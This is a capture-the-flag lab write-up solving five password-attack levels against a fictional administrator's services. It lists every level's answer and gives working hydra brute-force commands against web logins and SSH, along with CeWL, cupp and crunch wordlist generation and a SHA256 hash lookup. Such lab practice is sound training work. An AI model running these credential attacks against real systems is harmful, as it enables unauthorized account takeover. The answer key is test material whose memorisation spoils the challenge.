# Checkmate

Exploit weak password practices across Marco’s internal systems to achieve full compromise.

## Task 1. Challenge

<img src="images/Checkmate_1.png" title="" alt="" width="752"/>

Marco Bianchi, a systems administrator, recently deployed several internal services, including a firewall console, employee portal, social platform, and SSH access to critical infrastructure. Due to tight deadlines and operational pressure, Marco reused weak, predictable, and pattern-based passwords across multiple systems.  

Your objective is to conduct a password security assessment to identify weaknesses in Marco’s authentication practices.

<img src="images/Checkmate_2.png" title="" alt="" width="600"/>

Start by accessing the main application at **http://MACHINE_IP:5000**. From there, you will be guided through each stage of the challenge, uncovering and exploiting weaknesses in Marco’s password usage.

### Questions

What is the password for Level 1?

> 12345

What is the password for Level 2?

> excellence

What is the password for Level 3?

> Bianchi2495

What is the password for Level 4?

> family

What is the password for Level 5?

> Security2024!

## Write-up

<img src="images/Checkmate_3.png" title="" alt="" width="2880"/>

### Level 1

Lets check the firewall: 

<img src="images/Checkmate_4.png" title="" alt="" width="662"/>

Ok lets brute force the admin credential with **hydra**

```
hydra -l admin -P /usr/share/wordlists/rockyou.txt -f -V -t 4 -s 5001 10.48.130.220 http-post-form '/:username=^USER^&password=^PASS^:F=Invalid credentials.'
```

GOT ITTT: 

```
[ATTEMPT] target 10.48.130.220 - login "admin" - pass "12345" - 2 of 14344398 [child 1] (0/0)
```

> 12345

<img src="images/Checkmate_5.png" title="" alt="" width="2878"/>

### Level 2

<img src="images/Checkmate_6.png" title="" alt="" width="2880"/>

Access Employee Login:

<img src="images/Checkmate_7.png" title="" alt="" width="522"/>

Generate wordlist with **CeWL**:

```
cewl http://10.48.130.220:5002 -d 2 -m 5 -w wordlist.txt
```

Ok lets brute force the admin credential with **hydra**

```
hydra -l marco -P wordlist.txt -f -V -t 4 -s 5002 10.48.130.220 http-post-form '/login:username=^USER^&password=^PASS^:F=Invalid credentials.'
```

GOT ITTTT

```
[5002][http-post-form] host: 10.48.130.220   login: marco   password: excellence
```

> excellence

### Level 3

<img src="images/Checkmate_8.png" title="" alt="" width="2880"/>

Hint: Navigate to social.thm:5003 and derive Marco's password from personal info.

Hint: Use the details from jobs.thm to generate Marco’s password. 

According to the hint, we may generate password permutaion from these Marco's info:

<img src="images/Checkmate_9.png" title="" alt="" width="892"/>

We should use the tool called **cupp**: https://github.com/mebus/cupp

Clone it and run with: `python3 cupp.py -i`

```terminal
root@ip-10-48-110-204:~/cupp# python3 cupp.py -i
 ___________ 
   cupp.py!                 # Common
      \                     # User
       \   ,__,             # Passwords
        \  (oo)____         # Profiler
           (__)    )\   
              ||--|| *      [ Muris Kurgas | j0rgan@remote-exploit.org ]
                            [ Mebus | https://github.com/Mebus/]


[+] Insert the information about the victim to make a dictionary
[+] If you don't know all the info, just hit enter when asked! ;)

> First Name: Marco
> Surname: Bianchi
> Nickname: marky
> Birthdate (DDMMYYYY): 14021995
```

Ok we now have a wordlist: 

```
[+] Now making a dictionary...
[+] Sorting list and removing duplicates...
[+] Saving dictionary to marco.txt, counting 3158 words.
> Hyperspeed Print? (Y/n) : n
[+] Now load your pistolero with marco.txt and shoot! Good luck!
```

Ok bruteforce with Hydra:

```
hydra -l marco -P marco.txt -f -V -s 5003 10.48.130.220 http-post-form '/login:username=^USER^&password=^PASS^:F=Invalid credentials.'
```

GOT ITT

```
[5003][http-post-form] host: 10.48.130.220   login: marco   password: Bianchi2495
```

> Bianchi2495

### Level 4

<img src="images/Checkmate_10.png" title="" alt="" width="2628"/>

Let open network tab in devtool and try finding sth. There's a GET request to a picture: `d34a569ab7aaa54dacd715ae64953455d86b768846cd0085ef4e9e7471489b7b.png`

The challenge said the algorithm is **SHA256**. Lets crack it with hashes.com.

GOT ITT

> family

### Level 5

<img src="images/Checkmate_11.png" title="" alt="" width="2638"/>

Marco has a status:

<img src="images/Checkmate_12.png" title="" alt="" width="530"/>

Firstly, select each of 5 keyword mentioned in marco's status and capitalize it. 

Then, generate wordlist from it: `crunch 13 13 -t Security20%%! -o pass_marco.txt`

Ok, use it: 

```
hydra -l marco -P pass_marco.txt 10.48.130.220 -t 4 ssh
```

GOT ITTT

```
[22][ssh] host: 10.48.130.220   login: marco   password: Security2024!
```

> Security2024!

<img src="images/Checkmate_13.png" title="" alt="" width="2626"/>

---

6:12 PM, 05/12/2026 * Thv0n9K1nG